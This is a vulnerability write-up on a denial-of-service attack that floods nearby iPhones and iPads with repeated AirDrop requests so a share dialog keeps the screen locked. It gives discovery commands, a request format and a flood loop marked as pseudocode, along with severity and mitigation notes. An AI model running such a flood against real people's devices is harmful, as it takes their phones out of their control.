# AirDrop Proximity Denial of Service via Inescapable Modal Loop

## Overview

AirDrop device discovery on iOS/iPadOS can be abused to flood nearby device with repeated share requests, causing mandatory accept/decline modal to appear continuously and rendering device unresponsive. Requires only physical proximity (~10 m) and target set to "Everyone" — no authentication, pairing, or prior interaction needed. Device is fully locked until attacker stops or victim performs hard shutdown.

## Indicators of Vulnerability

- Target has AirDrop set to "Everyone" (Settings → General → AirDrop → Everyone)
- Running iOS/iPadOS pre-iOS 16.2 or unpatched
- Device discoverable over BLE without pairing requirement
- No rate-limiting or cooldown between successive incoming AirDrop requests
- Modal dialog cannot be dismissed while transfer in progress

## Exploitation Methodology

1. **Confirm target discoverable.** Use BLE scanner or macOS AirDrop picker.

   ```bash
   blueutil --inquiry 10
   # Look for Apple OUI (AC:DE:48, F0:D1:A9, etc.)
   ```

2. **Verify AirDrop set to "Everyone".** iOS 15 and earlier: Settings → General → AirDrop → Everyone. iOS 16+: Settings → General → AirDrop → Everyone for 10 Minutes (or Everyone). Control Centre: long-press connectivity tile.

3. **Initiate rapid share requests.** AirDrop uses BLE for discovery, WiFi Direct/AWDL for transfer. Repeated invocations targeting discovered peer ID trigger new modal per request.

   ```python
   # Pseudocode — conceptual representation of flood loop
   import subprocess, time

   target_peer = "<discovered-airdrop-peer-id>"

   while True:
       subprocess.run(["airdrop-send", "--peer", target_peer, "--file", "/tmp/test.txt"])
       time.sleep(0.1)
   ```

4. **Observe DoS condition.** Victim device displays mandatory "Accept / Decline" dialog per request. New request arrives before dismissal → modal replaced → device unresponsive to all input.

5. **Terminate.** Stop loop. Device recovers automatically.

## Example Requests and Responses

AirDrop operates over BLE and AWDL, not HTTP.

**BLE Discovery Advertisement (attacker observes)**

```
Frame type : Apple Continuity (type 0x05)
Service UUID: 0xFECA  (AirDrop)
Hash fields : Partial SHA-256 of sender Apple ID / phone number
```

**AWDL Share Request (attacker sends)**

```
Protocol  : AWDL over 802.11 (channel 6 / 149)
Payload   : AirDrop HTTPS request to recipient's local .local address
            POST /_airdrop/ask HTTP/1.1
            Host: <victim-awdl-hostname>.local
            Content-Type: application/x-apple-binary-plist

            {
              SenderID      = "<attacker-hash>";
              BundleID      = "com.apple.finder";
              ConvertMedia  = 0;
              FileMetadata  = ( { FileName = "test.txt"; ... } );
            }
```

**Victim response (before fix)**

```
HTTP/1.1 200 OK
# iOS displays modal immediately on /_airdrop/ask; no rate-limiting
```

## Validation and Impact Demonstration

**CONFIRM**

```bash
# Confirm BLE advertisement
blueutil --inquiry 10 | grep -i apple

# Confirm AirDrop peer visible in macOS Finder → AirDrop

# Send single manual request to confirm modal appears on target
```

**EXPLOIT**

Run rapid-send loop. Within 2–5 seconds victim device unable to dismiss dialog or switch apps.

**POC**

- Screen recording showing persistent modal dialog
- Timestamp log from sending script (e.g., 10+ requests/second)
- Confirmation victim cannot access other UI elements during loop
- Confirmation device recovers when loop stops

## Key Takeaways

- Zero-authentication proximity-based attack. "Everyone" mode is viable physical DoS against any nearby iOS/iPadOS device.
- Anonymous: attacker's Apple ID hash in BLE frame can be spoofed; victim receives no identifying info.
- Relevant for MDM-managed iOS fleets, kiosk deployments, public-proximity environments.
- Mitigation: "Contacts Only" or "No One" eliminates attack surface. iOS 16.2+ added 10-minute receiving limit for unknown senders.
- Severity P3 Medium — complete device lock for attack duration, but requires ~10 m proximity and non-default AirDrop setting on modern iOS.
